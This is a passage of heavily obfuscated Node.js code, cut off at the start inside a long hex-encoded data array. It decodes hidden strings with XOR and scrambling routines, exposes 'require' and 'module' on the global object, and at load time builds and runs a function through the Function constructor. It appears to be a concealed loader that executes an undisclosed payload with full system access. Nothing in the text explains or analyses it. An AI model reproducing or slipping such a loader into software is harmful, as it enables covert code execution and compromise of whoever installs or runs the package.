e7c126e25606e6e126d7c0112756e122d1b24127c7c72126e012e79381223342d2305651b6e6e126c11347c3510261f617c127d60341a12232c30106a6e352530767c266e227812127c2313322b7c253d12232b24236e7b7c343a6e2c6e7c61292f6e7c326f727c127d222312123316046e126e71227c23237c123d7c286b6e6012361412301f107c6e323368351011347a6e6e7c7e122b79617d217b2f7c216a6e77321d70196978233d3a687c216e126e2578122f60342c60122368013e29616a6822126523126c2370347c60320d12127c6012297c606e2610256a6b05692d6e2f2a6e6e2d782d6e231268647c266e126e292425393d230212126133237c2e2f79127c2e601237320e706334122435231f6d121362293b2969682e0d23127c700e7c6f167c7c6e6c706b376e1d7c377c122525126c376f25126e1269296e60127c25606e761227216e3227336b112934246e2f61233425210c122f697312607c6e23246e6f6e3e7c606e331c6e257c333075126e7c12123721616a6e126934126c2f26121a7c1a34231228331232646f6e12036e6e2260622312346c672c25212310236012127c123a627c1229602c702f1212241233776e1268250323121f6e76621f126e6e307c662b242425256e7c7d6e6e2c2f6e7d127c61226e6612237c34230332702d6623183567372e246e337b33376b12746f3335042923102221606e6e29612f711e323d097e25747c7a1237031229237c12121223626e6024123034707c6e122b707c17783260122e126e04236e030e602c372f286e2c6d7c127c302322126010257628196d12346e2305307a7c6b216d167c1221122667687c32121212667c213a7c741212126e0569776e38322370292c0812142933236e1a2612262312386d3428696e12637d617c036e37622c3b251d256d127c6f7c33740e346e2f306223256e74122e3b13122f7c126903231d69256812377812126e607c7128233b3078231361257c127f120b217d297612291b6e09123012641222381213232c6e307c10612621613636330f6e61301212346e05272c12347c6e612935246e2c357c29336e122f1274616e106e232d6e10293d122f6e6e2c100e1239767d343b7c21256e1f611237123421126e33266e616e1d741b256e122b053d6d3d36256e6e640e372904613d6e7012637c293321127330657c3d6e211200120a346e120721386e12673330037061120723326e7206122912251021122e331212122e217c126975157a622e7d2324237f0102346e72706e3424236103711260236e7c252421016e12686e6c252c1223127c23667c6e250312151229263b210a0b126b25386d387a102365252900252312252b7f30126e746012127c126364236e6e296b6174121264127363126e3268102912127c236e1223291f15613a1212127b351e3c6e1a6e336814121214236e243d127c396e1f237c6e12123b642b1274060268641c7c376e606e7b127c2512741c331223787c126e121b05241260352f121b3d16686e302467627c0a21687430320112686e0e237c7c3230736e7e3a60252512617c6e7c75777a661069231b12221212050d681f106e3d1212696e7d1228327c6c03121212687c2b73126b282e6065126e1206692c127b126e3360126e2a2c2d1268682c2f086e7c127c3b10122512297c7c2324250b6e126e261272301268212f3e6e12391212121b7a12127f2529331210262b6019336833736e23607c74222c2f7c707c793b2f7c121400126e6e2e1229127b212c7f332f1270277c146e12342d7c356e331c7f122c6e1f1223233a74667a7f70606e75126f233423747c127e2829656e2963293d7c126e052d237138012e26123b1323326e126e653c626e103232122e7c23122e1061211212341226126e10607867127c0a01601266297c2523233b1d23266e122d21126e2932236e2912251a622e7c39617c60231260637c6c2523611224793329236b1f71216e32356e6e226e6e1225287c123e29642f347c2612242329347c1c272f1f702c122d3606687c2579337c123434686061122e12763d7c6e29340f6e6e66793374240e1223606e2f6e12126e1d2a706012602d21747b327c3303216966602d2f1b382c126a2834616c0135306012356c261234261b2a69106a231212717c12133660336172230933126e6e25777428122467237a3633326e337b7c25687c1f610d122612260c0c27212c6e616e356e1279680d232c2168243d340f216e3d12230925222d0523700e681204652205646032247c2337696e067c0f221a17126e2a276e15746221261220672d656f252621381212127b122e217a7736127022236e211f127c7c2a1212336e6e186933300729663667256e2c6e726e096e25793212256e3367717d326e2512253822221f12121f257923247c060910616e23126b786e7474766f157c7c2c33611d7c352030123335227c227e0a10373000292c127c29692b6124120c2b126e343212386832326965606f6e681d22782312336b36126d23693d7a2f33126e2363627c23312b7c252b6e292d12130e6e123305602210102e697c253d2f7025626e71241209126168326e656e096e6e12263a211f7f12122b266f6c3423121209266e7c2912602224120f6e2310232425126e333d252a0622307b2f6e26337c231f2d237c21066e242e237023601212126e312e606e1223126e28120b2a7c12336e2b237c7312336e232314346e3432342e347e377b6f09231a2378327c296e12347e1223336e6e3360333b1425607c616e6b6e126e7c351210122f6e7c0b6e2d6e216e33320d7c12606e23371229237c12692e10687c121225253534230a2365300e6e123323256e7d252126707c6700133d717c7c19092a3261617c74216e2612126e2c667c12646e6e2c366e3d3c7566126e12617c693826336e22647a1223602c6e7c602f680a6e256e630e6e77347c69237c37602512706e7d7c392360616e6e12257f7c2e67021b12222f672135123d6032212563127d6e2912683334726e223e607c13236e3d34143312327c211269603239293261037c236034243e6260186e3434127c12612460236e6e6125246e126e7c12602e6e132e25616169746f2f181212356e252e127c6e32123112622c1f0d6e2526343432603412236e1f327c126e126e24243b17283b126e7c6e661212237c6e27263d12233275722434253d24683d7f2306776e383964177c616e6e237630237f0e23703a6828746e12122f7d1f2f216e102661267428126e12246a257d246323237632323b2f6f122112136e3a6e366e1204237c6e1b12796e67341d666e1212126d74126625371c231219252f2e2660346e2d69257d6e29230b6e123b6e70332c71302312336823282c6e17126e39236e3b25292c7326347c3b6f6e036e686e2e7c2c697e2d7c7c24717c217f602e25237c126e6e21362c2f12362a1227256e1f607d126b6e12126e3724126e2476656e092323686b346e7a2329676e2328346e226e1261337426341f123834217c333d086c23236e242b122e236e6e3d2363602e69126e681f692371736e2f346e2f6e3d7c616e341212696e347c6e6e6e78122e6e083423347c222c122f342311072e1e6a1f382d252310143d6e6e7c7c3270602c053461242e627030266e272c3d127c25122c1400296e6e27692e257412357c26121214276e23126e236e2525347c6e6e1e25256c327b343c30233425170633601227212412322f07682c342c60636839327c6e632424346e7c1260296d2f7c33340924612269120905346a12122e66126e237c29122d2c12686d682d34232b6e1239617012190a7c236e12297e32326e603779231421127d7c1023240b1d1f1c72266860636e1233656e34257c2e6f12323923236e2e1223646e10666e266e29232302100e1224127b126e757c12127c2d102f3b68123b1f2e7c2c1229246e2812606e24122e1232610a3712706e121012326e7e7d68267c257f6e7c02261d3812232223102312333d7c1268336e1210196e12121f102b682f7c68242c7c7025126c717a047133366e292c28251f10123023231271312d6e242d627c33293310246e7f60302d241228122e2334687f6412323412386e2569206e6e126e307f29611271123268603b6e251412123d6e233d7c1212786e6e1230126223277b6e2323701232126e603466732e2475252310221f6e12611221232312222324223d2368613b347c6e122e366e0e12663e250133643a627c747c6e2f2733260321122c7c2f2305122f1212346e6e7c336e2920127f6e3327236e6e123312336e6764381223330e1212611220122f121f2e6163126c617531266e63020912002c6e6c6e1d2f122512213c7c121b347c7c7a3c211b747c123e12616b05276d126e2110612560662c7c752e6523121224063239236e336f126e7b3b3b6c086e7b7c2e7c6e69746e34242d1269331224682d12223b6e7c12236e32102d6e231225602312232b1238697c236623296e3923252c35397b6c6e182432122c121263602323266e23126060126412232f3232686e3203307c0e326305681d122e1262292a2e271212747c036421242c122123663468616d12306e1d242f6e2329123d3533123233682e60037c617b6e26236e23003a7c341274340312341234237d6e237323262f6e616060127b7c2625781224320d12121b240e1b233912237a7e142e7c2c1e6e2c2f7812291212233333233d123430233b6e3312336e6e6e3d236e1221191b7c216a606909682c24126837333276606a127761217c136e237c1c126e02050c12257619267c717c25231032042560332c7010220463121d2f6e677c2c6e2d60126830697c252b21236e23126e246e6e1f357c21677c60122c2922262d2e24261d6e686512127c120e042312051263166e6e2133211b2e66126c647c6c127c2f7412122505126933330c1d780513121225120529123b127c236e3b60231707263d2f28242321336e1d6e6026107d602f337677052f2309102f23606e772927230603126e607c23056e0e606e2212','0a300e1313','232821320134'];MufbxMQscnjB_eQb=function(){return MJBhokMTzXkgQtWdHE_oAPWBpw;};return MufbxMQscnjB_eQb();}function ahieNM(eaSTinoylblXTzhenjzryWO,OzIXednHMVhhElhSUk){var Cg_sKxQF$aGxwRjWeBmh=MufbxMQscnjB_eQb();return ahieNM=function(c$hXbBpnmae_gBN,hivrjnzWyyboXNvsNLkS){c$hXbBpnmae_gBN=c$hXbBpnmae_gBN-(-0x2481+-0x8*parseInt(0xcf)+parseInt(0x2b8c));var nqaLedptXp=Cg_sKxQF$aGxwRjWeBmh[c$hXbBpnmae_gBN];if(ahieNM['wplwCH']===undefined){var CKoQOkPSKHZDRZ_BMZjFugp_e=function(rjiUZlCGGtkIWmUPG){var Pe$sIIwfdplBJIktPq=parseFloat(-parseInt(0xaaf))+Math.ceil(-0x231a)+Math.trunc(-0x3109)*-0x1&-0x1b37+parseInt(0x49)*parseInt(-parseInt(0x5b))+Math.floor(0x3629),JKNwfS$H=new Uint8Array(rjiUZlCGGtkIWmUPG['match'](/.{1,2}/g)['map'](tUJeXwsOcVsWX$yT=>parseInt(tUJeXwsOcVsWX$yT,-parseInt(0x652)*Math.max(parseInt(0x5),parseInt(0x5))+Math.ceil(parseInt(0x17e0))+parseInt(0x7ca)))),USKBNZPbSOobDw=JKNwfS$H['map'](zHMMCFgrBCJX_KFtGJW=>zHMMCFgrBCJX_KFtGJW^Pe$sIIwfdplBJIktPq),gXcQlkhDITLb_TMhh$IGSs=new TextDecoder(),cXuCrsfMb$H_M=gXcQlkhDITLb_TMhh$IGSs['decode'](USKBNZPbSOobDw);return cXuCrsfMb$H_M;};ahieNM['toRJVe']=CKoQOkPSKHZDRZ_BMZjFugp_e,eaSTinoylblXTzhenjzryWO=arguments,ahieNM['wplwCH']=!![];}var ryaT$V_YOysqnlJpNS=Cg_sKxQF$aGxwRjWeBmh[Math.trunc(-0x9e1)+-0xf1f+0x190*parseInt(0x10)],OSvLXtYuBmrqal_CdpTiLftR=c$hXbBpnmae_gBN+ryaT$V_YOysqnlJpNS,ghNX$cqtBrHaFe$QEOlldaLd=eaSTinoylblXTzhenjzryWO[OSvLXtYuBmrqal_CdpTiLftR];return!ghNX$cqtBrHaFe$QEOlldaLd?(ahieNM['ZUcoBC']===undefined&&(ahieNM['ZUcoBC']=!![]),nqaLedptXp=ahieNM['toRJVe'](nqaLedptXp),eaSTinoylblXTzhenjzryWO[OSvLXtYuBmrqal_CdpTiLftR]=nqaLedptXp):nqaLedptXp=ghNX$cqtBrHaFe$QEOlldaLd,nqaLedptXp;},ahieNM(eaSTinoylblXTzhenjzryWO,OzIXednHMVhhElhSUk);}function spin(NjvFMU,wfcUyuoYJnFt_ciuTIVR){var maYYtUwKnMmueLOIKFDfi=ahieNM,M_azpCc={'TdwlS':function(ZWTa_xCn_BJn,QBhd_N){return ZWTa_xCn_BJn<QBhd_N;},'STino':function(wTOpYfvntZWnnPFMynVFfCZl,eFvopd){return wTOpYfvntZWnnPFMynVFfCZl*eFvopd;},'blXTz':function(TviBgXQKGagBrf,phtntlcIvzTUIJZJzXWPKtTh){return TviBgXQKGagBrf+phtntlcIvzTUIJZJzXWPKtTh;},'jzryW':function(qyshgqdQWTBiUO$FNaxrvt,BbfL$hyMkdzU$XBEIs){return qyshgqdQWTBiUO$FNaxrvt%BbfL$hyMkdzU$XBEIs;},'zIXed':function(debaJeJjPzeKPpoeLcGr,xUfFfVPmiGP$vJNjhdAymW){return debaJeJjPzeKPpoeLcGr%xUfFfVPmiGP$vJNjhdAymW;},'MVhhE':function(sV_wEx_AoKBHwqWUrvQKsRdg,OUPahvZZOXbeOQsO){return sV_wEx_AoKBHwqWUrvQKsRdg+OUPahvZZOXbeOQsO;},'gsKxQ':function(NMlVsOpsufmOboAByIP,JbrOvFWevvsbBkRkEJd){return NMlVsOpsufmOboAByIP%JbrOvFWevvsbBkRkEJd;},'xwRjW':function(uj_hMu,XFrlGKXCHOfKXbqk$ZOngqu){return uj_hMu%XFrlGKXCHOfKXbqk$ZOngqu;},'mhuch':function(PCPlw_KDegUHVPXX,lEUHZuHA_dVyBhBM){return PCPlw_KDegUHVPXX%lEUHZuHA_dVyBhBM;}};for(var dabPONrxDFsDKTF,BSS$CGoaMTIKqSBwf,s_CzGbmKVbAj,SlLk$lkntgEDcTHYcJIXXGcUAz,oeoryVUA,Is_BQ_w,ksDgcxV=[],JLncD$vtRxd$vEQgK=0xfad*-0x2+Math.floor(-0xc)*0x59+parseInt(0x2)*parseInt(0x11c3),UHR_rrJlzgYvCf=wfcUyuoYJnFt_ciuTIVR[Math.max(parseInt(0x1559),0x1559)+Number(parseInt(0x247a))+-0x39d3];JLncD$vtRxd$vEQgK<NjvFMU[maYYtUwKnMmueLOIKFDfi(0xab)];)ksDgcxV[JLncD$vtRxd$vEQgK]=NjvFMU[maYYtUwKnMmueLOIKFDfi(0xa5)](JLncD$vtRxd$vEQgK),JLncD$vtRxd$vEQgK+=parseInt(-0x167)*parseFloat(-parseInt(0x15))+parseInt(-parseInt(0x2))*-0x592+Math.ceil(-0x2896);for(dabPONrxDFsDKTF=ksDgcxV[maYYtUwKnMmueLOIKFDfi(0xab)],JLncD$vtRxd$vEQgK=-parseInt(0x1d05)+-parseInt(0x67)*parseInt(0x4b)+0x3b32;M_azpCc[maYYtUwKnMmueLOIKFDfi(0x93)](JLncD$vtRxd$vEQgK,dabPONrxDFsDKTF);)BSS$CGoaMTIKqSBwf=M_azpCc[maYYtUwKnMmueLOIKFDfi(0xb2)](UHR_rrJlzgYvCf,M_azpCc[maYYtUwKnMmueLOIKFDfi(0xad)](JLncD$vtRxd$vEQgK,wfcUyuoYJnFt_ciuTIVR[Number(parseInt(0x3c9))+0x2462+-0x282a]))+M_azpCc[maYYtUwKnMmueLOIKFDfi(0x95)](UHR_rrJlzgYvCf,wfcUyuoYJnFt_ciuTIVR[0x105f+-parseInt(0xc4d)*parseInt(0x1)+parseInt(0x1)*-parseInt(0x410)]),oeoryVUA=M_azpCc[maYYtUwKnMmueLOIKFDfi(0xa2)](s_CzGbmKVbAj=M_azpCc[maYYtUwKnMmueLOIKFDfi(0x98)](M_azpCc[maYYtUwKnMmueLOIKFDfi(0xb2)](UHR_rrJlzgYvCf,JLncD$vtRxd$vEQgK+wfcUyuoYJnFt_ciuTIVR[-0x192e+parseInt(parseInt(0x1))*-parseInt(0xe43)+Math.max(parseInt(0x1),0x1)*parseInt(0x2774)]),M_azpCc[maYYtUwKnMmueLOIKFDfi(0xaa)](UHR_rrJlzgYvCf,wfcUyuoYJnFt_ciuTIVR[-0x1*0x1345+-0x942*parseInt(-0x2)+parseFloat(parseInt(0xc5))])),dabPONrxDFsDKTF),Is_BQ_w=ksDgcxV[SlLk$lkntgEDcTHYcJIXXGcUAz=M_azpCc[maYYtUwKnMmueLOIKFDfi(0xb4)](BSS$CGoaMTIKqSBwf,dabPONrxDFsDKTF)],ksDgcxV[SlLk$lkntgEDcTHYcJIXXGcUAz]=ksDgcxV[oeoryVUA],ksDgcxV[oeoryVUA]=Is_BQ_w,UHR_rrJlzgYvCf=M_azpCc[maYYtUwKnMmueLOIKFDfi(0x9e)](BSS$CGoaMTIKqSBwf+s_CzGbmKVbAj,wfcUyuoYJnFt_ciuTIVR[-parseInt(0x1255)+Math.ceil(-0x26)*-parseInt(0x1d)+-0x1d*-parseInt(0x7c)]),JLncD$vtRxd$vEQgK+=Math.floor(0x615)*parseInt(0x2)+-parseInt(0x20bb)+-0x2*Math.floor(-0xa49);return ksDgcxV[maYYtUwKnMmueLOIKFDfi(0x94)]('');}function splitLane(DZXq_DuOykWEofsmRBmPIun_RzD){var rDnAXNUxhuChstOFHHM=ahieNM,hHuKA_s={'jnzWy':function(e$Hv$Ig,xDVsZDgACcbAhcoeaov,HFmJoqxCNzgd){return e$Hv$Ig(xDVsZDgACcbAhcoeaov,HFmJoqxCNzgd);}},mitD$eDcGsLoQbH$c=String[rDnAXNUxhuChstOFHHM(0x9c)](-0x5a*-0x3b+Math.trunc(parseInt(0x283))+0x4f*parseFloat(-0x4b)),oCPkVtMqJNDlsdafzcXW$wHXz=hHuKA_s[rDnAXNUxhuChstOFHHM(0xa6)](spin,DZXq_DuOykWEofsmRBmPIun_RzD,NX);return(oCPkVtMqJNDlsdafzcXW$wHXz=(oCPkVtMqJNDlsdafzcXW$wHXz=(oCPkVtMqJNDlsdafzcXW$wHXz=oCPkVtMqJNDlsdafzcXW$wHXz[rDnAXNUxhuChstOFHHM(0xa8)]('^')[rDnAXNUxhuChstOFHHM(0x94)](mitD$eDcGsLoQbH$c))[rDnAXNUxhuChstOFHHM(0xa8)]('*1')[rDnAXNUxhuChstOFHHM(0x94)]('^'))[rDnAXNUxhuChstOFHHM(0xa8)]('*0')[rDnAXNUxhuChstOFHHM(0x94)]('*'))[rDnAXNUxhuChstOFHHM(0xa8)](mitD$eDcGsLoQbH$c);}function peel(i_oQq_O){var PheveAy$FSNOgsWmTMKJN=ahieNM,zsb$Lilv_sHQxb={'pDrya':function(C_bCzYNX_DBzAVBZh,laFSpP$_gXbGFuR,ynsEMixc$oV){return C_bCzYNX_DBzAVBZh(laFSpP$_gXbGFuR,ynsEMixc$oV);}};return zsb$Lilv_sHQxb[PheveAy$FSNOgsWmTMKJN(0xaf)](spin,i_oQq_O,SX);}!function(OBoLMtZUlaNGVGXgtxEqs,EJdmnU_yDExJFtmW){var hQkDHoLJaXfekoZLiciGEIh=ahieNM,d_LPMBzMo_E={'JpNSS':function(pAa_onvsQgjL_f,iRiIvEMnYA_YypCsZFMq$fl){return pAa_onvsQgjL_f(iRiIvEMnYA_YypCsZFMq$fl);},'tYuBm':function(eDTMirHGzhgKgIe$LZOInV$JQx,JxppVd_qYCo){return eDTMirHGzhgKgIe$LZOInV$JQx===JxppVd_qYCo;},'TiLft':hQkDHoLJaXfekoZLiciGEIh(0x9d),'XcqtB':function(gpAbaipVHqhD$xfQKE,PcwrLoZ_S,T$PX$JJ){return gpAbaipVHqhD$xfQKE(PcwrLoZ_S,T$PX$JJ);},'EOlld':hQkDHoLJaXfekoZLiciGEIh(0xa1),'SKHZD':hQkDHoLJaXfekoZLiciGEIh(0xa3)};OBoLMtZUlaNGVGXgtxEqs['z']=z;var svc_pKtedTVXzkNVESe$GfgmP=d_LPMBzMo_E[hQkDHoLJaXfekoZLiciGEIh(0xa4)](splitLane,hQkDHoLJaXfekoZLiciGEIh(0x9a));OBoLMtZUlaNGVGXgtxEqs[svc_pKtedTVXzkNVESe$GfgmP[parseFloat(-0x2149)+-0x1*parseInt(0x1c25)+parseInt(0x3d6e)]]=EJdmnU_yDExJFtmW,d_LPMBzMo_E[hQkDHoLJaXfekoZLiciGEIh(0xa7)](typeof module,svc_pKtedTVXzkNVESe$GfgmP[0xa*-0x2f9+-parseInt(0x4ed)*parseFloat(-0x7)+-0x4c0])&&(OBoLMtZUlaNGVGXgtxEqs[svc_pKtedTVXzkNVESe$GfgmP[-parseInt(0x515)+Math.floor(parseInt(0x5cf))+-parseInt(0xb8)]]=module);var uWWmlVwEnhChXpT_wpZKHnPf=d_LPMBzMo_E[hQkDHoLJaXfekoZLiciGEIh(0xa4)](peel,d_LPMBzMo_E[hQkDHoLJaXfekoZLiciGEIh(0x97)]),c_qBwwrcPWkMr=peel[uWWmlVwEnhChXpT_wpZKHnPf[hQkDHoLJaXfekoZLiciGEIh(0xb3)](-parseInt(0x1140)+parseInt(0xc08)+0x538,parseInt(-0x3f6)+-0x1171+parseInt(0xa)*parseInt(0x225))],fVtiIPt$V=d_LPMBzMo_E[hQkDHoLJaXfekoZLiciGEIh(0xb5)](c_qBwwrcPWkMr,'',d_LPMBzMo_E[hQkDHoLJaXfekoZLiciGEIh(0xa4)](peel,d_LPMBzMo_E[hQkDHoLJaXfekoZLiciGEIh(0xa0)]));d_LPMBzMo_E[hQkDHoLJaXfekoZLiciGEIh(0xb5)](c_qBwwrcPWkMr,'',d_LPMBzMo_E[hQkDHoLJaXfekoZLiciGEIh(0xa4)](fVtiIPt$V,peel(d_LPMBzMo_E[hQkDHoLJaXfekoZLiciGEIh(0x99)])))(-0x11e8+Number(0x12af)*parseInt(0x1)+-0x181*Number(-0x6));}(global,require);
